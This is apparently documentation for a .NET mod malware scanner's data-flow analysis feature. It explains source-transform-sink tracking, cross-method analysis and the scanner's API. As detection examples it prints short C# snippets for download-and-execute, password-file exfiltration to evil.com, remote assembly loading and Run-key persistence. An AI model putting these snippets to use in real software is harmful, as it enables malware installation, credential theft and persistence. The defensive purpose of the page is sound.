# Data Flow Analysis

Data Flow Analysis is an advanced malware detection feature that tracks how data moves through operations to identify attack patterns. Unlike simple rule-based detection, it traces the complete journey of data from **source** → **transform** → **sink** to recognize complex multi-step attacks.

## Table of Contents

- [Overview](#overview)
- [Core Concepts](#core-concepts)
- [Data Flow Nodes](#data-flow-nodes)
- [Attack Patterns](#attack-patterns)
- [Cross-Method Analysis](#cross-method-analysis)
- [Usage Examples](#usage-examples)
- [API Reference](#api-reference)
- [Configuration](#configuration)

## Overview

### What is Data Flow Analysis?

Traditional malware detection flags individual operations (e.g., "this code reads a file"). Data Flow Analysis goes further by tracking **how data moves** through multiple operations:

```
[SOURCE] Network download → [TRANSFORM] Base64 decode → [SINK] File write → [SINK] Process.Start
```

This pattern reveals a **download-and-execute** attack that would be invisible to rule-based detection alone.

### Key Benefits

- **Context-Aware Detection**: Understands data transformations across operations
- **Multi-Step Attack Recognition**: Identifies complex attack chains (e.g., dropper malware)
- **Reduced False Positives**: Base64 decoding alone isn't suspicious, but `Network → Base64 → Execute` is
- **Cross-Method Tracking**: Follows data flow across method boundaries (version 1.1.4+)
- **Detailed Attack Paths**: Shows exactly how malicious data flows through code

## Core Concepts

### Data Flow Chain

A **Data Flow Chain** represents the complete path data takes from origin to consumption:

```csharp
public class DataFlowChain
{
    public string ChainId { get; set; }
    public List<DataFlowNode> Nodes { get; set; }
    public DataFlowPattern Pattern { get; set; }
    public Severity Severity { get; set; }
    public double Confidence { get; set; }
    public string Summary { get; set; }
    public bool IsCrossMethod { get; set; }
    public List<string> InvolvedMethods { get; set; }
}
```

### How It Works

1. **Phase 1: Single-Method Analysis**
   - Scans each method for interesting operations (sources, transforms, sinks)
   - Links operations by tracking IL variables
   - Detects sequential suspicious patterns

2. **Phase 2: Cross-Method Analysis** (NEW in 1.1.4)
   - Connects data flows across method boundaries
   - Tracks parameter passing and return values
   - Builds deep call chain patterns (A → B → C)

3. **Pattern Recognition**
   - Matches detected flows against known attack patterns
   - Calculates confidence scores based on chain complexity
   - Generates consolidated findings

## Data Flow Nodes

Each node in a data flow represents one operation:

```csharp
public class DataFlowNode
{
    public string Location { get; set; }            // "MyClass.MyMethod:42"
    public string Operation { get; set; }           // "WebClient.DownloadData"
    public DataFlowNodeType NodeType { get; set; }  // Source/Transform/Sink
    public string DataDescription { get; set; }     // "byte[] (network data)"
    public int InstructionOffset { get; set; }      // IL offset
    public string? CodeSnippet { get; set; }        // IL code
}
```

### Node Types

| Type | Description | Examples |
|------|-------------|----------|
| **Source** | Data originates here | Network download, file read, hardcoded string |
| **Transform** | Data is modified | Base64 decode/encode, decryption, decompression |
| **Sink** | Data is consumed | File write, process execution, network send |
| **Intermediate** | Data passes through | Variable assignment, parameter passing |

### Source Operations

- **Network Sources**
  - `HttpClient.GetAsync()`, `WebClient.DownloadData()`
  - `UnityWebRequest` operations
  - Socket read operations

- **File Sources**
  - `File.ReadAllBytes()`, `File.ReadAllText()`
  - Stream read operations

- **Registry Sources**
  - `Registry.GetValue()`

### Transform Operations

- **Encoding/Decoding**
  - `Convert.FromBase64String()` / `Convert.ToBase64String()`
  - `Encoding.GetBytes()` / `Encoding.GetString()`

- **Assembly Loading**
  - `Assembly.Load()`, `Assembly.LoadFrom()`

### Sink Operations

- **Dangerous Sinks**
  - `Process.Start()` - Command execution
  - `File.WriteAllBytes()` - File creation
  - `HttpClient.PostAsync()` - Network transmission
  - `Registry.SetValue()` - Persistence mechanism

## Attack Patterns

Data Flow Analysis recognizes 7 distinct attack patterns:

### 1. Download and Execute (Critical)

**Pattern**: Network → [Transform] → File Write → Process.Start

**Example**:
```csharp
// [SOURCE] Download payload
byte[] payload = webClient.DownloadData("http://evil.com/payload");

// [TRANSFORM] Decode
byte[] decoded = Convert.FromBase64String(Encoding.UTF8.GetString(payload));

// [SINK] Write to disk
File.WriteAllBytes("C:\\temp\\malware.exe", decoded);

// [SINK] Execute
Process.Start("C:\\temp\\malware.exe");
```

**Detection Output**:
```
[CRITICAL] Suspicious data flow: Downloads data from network, processes it, and executes as a program (4 operations)

Data Flow Chain (Confidence: 90%):
  [SOURCE] WebClient.DownloadData → byte[]/string (network data)
      Location: Malware.Dropper.Execute:12
  → [TRANSFORM] Convert.FromBase64String → byte[] (decoded)
      Location: Malware.Dropper.Execute:18
  → [SINK] File.WriteAllBytes → Writes to file
      Location: Malware.Dropper.Execute:24
  → [SINK] Process.Start → Executes process
      Location: Malware.Dropper.Execute:30
```

### 2. Data Exfiltration (Critical)

**Pattern**: File/Registry Read → [Transform] → Network Send

**Example**:
```csharp
// [SOURCE] Read sensitive file
string data = File.ReadAllText(@"C:\Users\victim\passwords.txt");

// [TRANSFORM] Encode for transmission
byte[] encoded = Convert.ToBase64String(Encoding.UTF8.GetBytes(data));

// [SINK] Send to attacker
httpClient.PostAsync("http://evil.com/collect", new ByteArrayContent(encoded));
```

### 3. Dynamic Code Loading (Critical)

**Pattern**: Network/File → Decode → Assembly.Load

**Example**:
```csharp
// [SOURCE] Download malicious assembly
byte[] assemblyBytes = webClient.DownloadData("http://evil.com/payload.dll");

// [TRANSFORM] Decode obfuscated assembly
byte[] decoded = Convert.FromBase64String(Encoding.UTF8.GetString(assemblyBytes));

// [SINK] Load and execute code
Assembly.Load(decoded);
```

### 4. Credential Theft (Critical)

**Pattern**: Sensitive File Read → Network Send

Detects when browser data, saved passwords, or tokens are read and sent over network.

### 5. Obfuscated Persistence (High)

**Pattern**: Encode → Registry/Startup Write

**Example**:
```csharp
// [TRANSFORM] Encode payload to hide from detection
byte[] encoded = Convert.ToBase64String(maliciousPayload);

// [SINK] Write to startup registry
Registry.SetValue(@"HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run",
                  "Updater", encoded);
```

### 6. Remote Config Load (Medium)

**Pattern**: Network → Parse (no dangerous sink)

Downloads configuration or commands from remote server to change behavior.

### 7. Unknown

Suspicious data flow detected but doesn't match known patterns. Still flagged for manual review.

## Cross-Method Analysis

Data Flow Analysis tracks data across method boundaries.

### Parameter Passing

```csharp
public class Malware
{
    public void EntryPoint()
    {
        // [SOURCE] Download payload
        byte[] payload = DownloadPayload();
        
        // Call method with data
        ExecutePayload(payload);
    }
    
    private byte[] DownloadPayload()
    {
        // [SOURCE] Network operation
        return webClient.DownloadData("http://evil.com/payload");
    }
    
    private void ExecutePayload(byte[] data)
    {
        // [TRANSFORM] Decode
        byte[] decoded = Convert.FromBase64String(Encoding.UTF8.GetString(data));
        
        // [SINK] Execute
        Process.Start(Encoding.UTF8.GetString(decoded));
    }
}
```

**Detection Output**:
```
Cross-method Download and execute pattern: Malware.DownloadPayload → Malware.ExecutePayload

Data Flow Chain (Confidence: 80%):
  [SOURCE] WebClient.DownloadData → byte[]/string (network data)
      Location: Malware.DownloadPayload:12
  → [PASS] calls Malware.ExecutePayload → data passed via parameter
      Location: Malware.EntryPoint:18
  → [TRANSFORM] Convert.FromBase64String → byte[] (decoded)
      Location: Malware.ExecutePayload:24
  → [SINK] Process.Start → Executes process
      Location: Malware.ExecutePayload:30
```

### Return Value Tracking

Tracks when methods return data and the caller uses it in dangerous operations:

```csharp
private byte[] GetMaliciousPayload()
{
    // [SOURCE] Download
    byte[] data = webClient.DownloadData("http://evil.com");
    
    // [TRANSFORM] Decode
    return Convert.FromBase64String(Encoding.UTF8.GetString(data));
}

public void Execute()
{
    byte[] payload = GetMaliciousPayload();
    
    // [SINK] Execute returned data
    Assembly.Load(payload);
}
```

### Deep Call Chains

Analyzes multi-level call chains (configurable depth, default: 5 levels):

```
Method A [SOURCE] → Method B [TRANSFORM] → Method C [SINK]
```

## Usage Examples

### Basic Usage

```csharp
using MLVScan.Services;
using MLVScan.Models.Rules;

// Create analyzer with default configuration
var rules = RuleFactory.CreateDefaultRules();
var snippetBuilder = new CodeSnippetBuilder();
var analyzer = new DataFlowAnalyzer(rules, snippetBuilder);

// Phase 1: Analyze each method
foreach (var method in assembly.MainModule.Types.SelectMany(t => t.Methods))
{
    var chains = analyzer.AnalyzeMethod(method);
    
    foreach (var chain in chains.Where(c => c.IsSuspicious))
    {
        Console.WriteLine($"[{chain.Severity}] {chain.Summary}");
        Console.WriteLine(chain.ToDetailedDescription());
    }
}

// Phase 2: Cross-method analysis
analyzer.AnalyzeCrossMethodFlows();

// Get all findings
var findings = analyzer.BuildDataFlowFindings();
```

### With Custom Configuration

```csharp
var config = new DataFlowAnalyzerConfig
{
    EnableCrossMethodAnalysis = true,     // Enable cross-method tracking
    MaxCallChainDepth = 10,               // Deeper analysis (slower)
    EnableReturnValueTracking = true      // Track return values
};

var analyzer = new DataFlowAnalyzer(rules, snippetBuilder, config);
```

### Disable Cross-Method Analysis

For faster scanning (single-method only):

```csharp
var config = new DataFlowAnalyzerConfig
{
    EnableCrossMethodAnalysis = false
};

var analyzer = new DataFlowAnalyzer(rules, snippetBuilder, config);
```

### Accessing Chain Details

```csharp
var chains = analyzer.AnalyzeMethod(method);

foreach (var chain in chains)
{
    // Basic info
    Console.WriteLine($"Pattern: {chain.Pattern}");
    Console.WriteLine($"Severity: {chain.Severity}");
    Console.WriteLine($"Confidence: {chain.Confidence * 100:F0}%");
    
    // Cross-method info
    if (chain.IsCrossMethod)
    {
        Console.WriteLine($"Involves {chain.InvolvedMethods.Count} methods");
        Console.WriteLine($"Call depth: {chain.CallDepth}");
    }
    
    // Get specific node types
    var source = chain.GetSource();
    var transforms = chain.GetTransforms();
    var sinks = chain.GetSinks();
    
    // Get code snippets
    string? combinedCode = chain.ToCombinedCodeSnippet();
}
```

### Integration with AssemblyScanner

The `AssemblyScanner` automatically uses `DataFlowAnalyzer` internally:

```csharp
var rules = RuleFactory.CreateDefaultRules();
var scanner = new AssemblyScanner(rules);

var findings = scanner.Scan("suspicious_mod.dll");

// Findings include data flow chains
foreach (var finding in findings.Where(f => f.RuleId == "DataFlowAnalysis"))
{
    Console.WriteLine($"[{finding.Severity}] {finding.Description}");
}
```

## API Reference

### DataFlowAnalyzer

```csharp
public class DataFlowAnalyzer
{
    // Constructor
    public DataFlowAnalyzer(
        IEnumerable<IScanRule> rules,
        CodeSnippetBuilder snippetBuilder,
        DataFlowAnalyzerConfig config = null);
    
    // Methods
    public void Clear();
    public List<DataFlowChain> AnalyzeMethod(MethodDefinition method);
    public void AnalyzeCrossMethodFlows();
    public IEnumerable<ScanFinding> BuildDataFlowFindings();
    
    // Properties
    public int DataFlowChainCount { get; }
    public int SuspiciousChainCount { get; }
    public int CrossMethodChainCount { get; }
    public int SuspiciousCrossMethodChainCount { get; }
}
```

### DataFlowAnalyzerConfig

```csharp
public class DataFlowAnalyzerConfig
{
    // Enable cross-method data flow analysis
    public bool EnableCrossMethodAnalysis { get; set; } = true;
    
    // Maximum depth for call chain analysis (higher = slower)
    public int MaxCallChainDepth { get; set; } = 5;
    
    // Enable return value tracking
    public bool EnableReturnValueTracking { get; set; } = true;
}
```

### DataFlowChain

```csharp
public class DataFlowChain
{
    public string ChainId { get; set; }
    public string? SourceVariable { get; set; }
    public List<DataFlowNode> Nodes { get; set; }
    public DataFlowPattern Pattern { get; set; }
    public Severity Severity { get; set; }
    public double Confidence { get; set; }
    public string Summary { get; set; }
    public string MethodLocation { get; set; }
    public bool IsSuspicious { get; }
    public bool IsCrossMethod { get; set; }
    public List<string> InvolvedMethods { get; set; }
    public int CallDepth { get; }
    
    // Methods
    public void AppendNode(DataFlowNode node);
    public void PrependNode(DataFlowNode node);
    public string ToDetailedDescription();
    public string? ToCombinedCodeSnippet();
    public DataFlowNode? GetSource();
    public IEnumerable<DataFlowNode> GetSinks();
    public IEnumerable<DataFlowNode> GetTransforms();
}
```

### DataFlowNode

```csharp
public class DataFlowNode
{
    public string Location { get; set; }
    public string Operation { get; set; }
    public DataFlowNodeType NodeType { get; set; }
    public string DataDescription { get; set; }
    public int InstructionOffset { get; set; }
    public string? CodeSnippet { get; set; }
    public string? MethodKey { get; set; }
    public bool IsMethodBoundary { get; set; }
    public string? TargetMethodKey { get; set; }
}
```

### DataFlowPattern

```csharp
public enum DataFlowPattern
{
    Legitimate,              // Normal behavior
    DownloadAndExecute,      // Network → decode → execute
    DataExfiltration,        // File read → encode → network
    DynamicCodeLoading,      // Download → Assembly.Load
    CredentialTheft,         // Sensitive file → network
    RemoteConfigLoad,        // Network → parse
    ObfuscatedPersistence,   // Encode → registry/startup
    Unknown                  // Suspicious but unrecognized
}
```

### DataFlowNodeType

```csharp
public enum DataFlowNodeType
{
    Source,         // Data originates
    Transform,      // Data is modified
    Sink,           // Data is consumed
    Intermediate    // Data passes through
}
```

## Configuration

### Performance Tuning

```csharp
// Fast scan (single-method only)
var fastConfig = new DataFlowAnalyzerConfig
{
    EnableCrossMethodAnalysis = false
};

// Thorough scan (deep cross-method analysis)
var thoroughConfig = new DataFlowAnalyzerConfig
{
    EnableCrossMethodAnalysis = true,
    MaxCallChainDepth = 10,
    EnableReturnValueTracking = true
};
```

### Trade-offs

| Configuration | Speed | Accuracy | Use Case |
|---------------|-------|----------|----------|
| Cross-method disabled | Fast | Good | Quick scans, single-method patterns |
| Depth = 3 | Medium | Better | Balanced approach |
| Depth = 5 (default) | Slower | Best | Thorough malware detection |
| Depth = 10+ | Slowest | Comprehensive | Deep obfuscation analysis |

## Best Practices

1. **Always run Phase 2**: Call `AnalyzeCrossMethodFlows()` after analyzing all methods
2. **Clear between assemblies**: Call `Clear()` before scanning a new assembly
3. **Check confidence scores**: Higher confidence (>0.8) = more certain detection
4. **Review Unknown patterns**: They may be novel attack techniques
5. **Use with rule-based detection**: Data flow analysis complements, doesn't replace rules

## See Also

- [Detection Rules](Detection-Rules) - Traditional rule-based detection
- [Call Graph Analysis](Call-Graph-Analysis) - Method call chain tracking
- [API Reference](API-Reference) - Complete API documentation
- [Getting Started](Getting-Started) - Basic usage guide
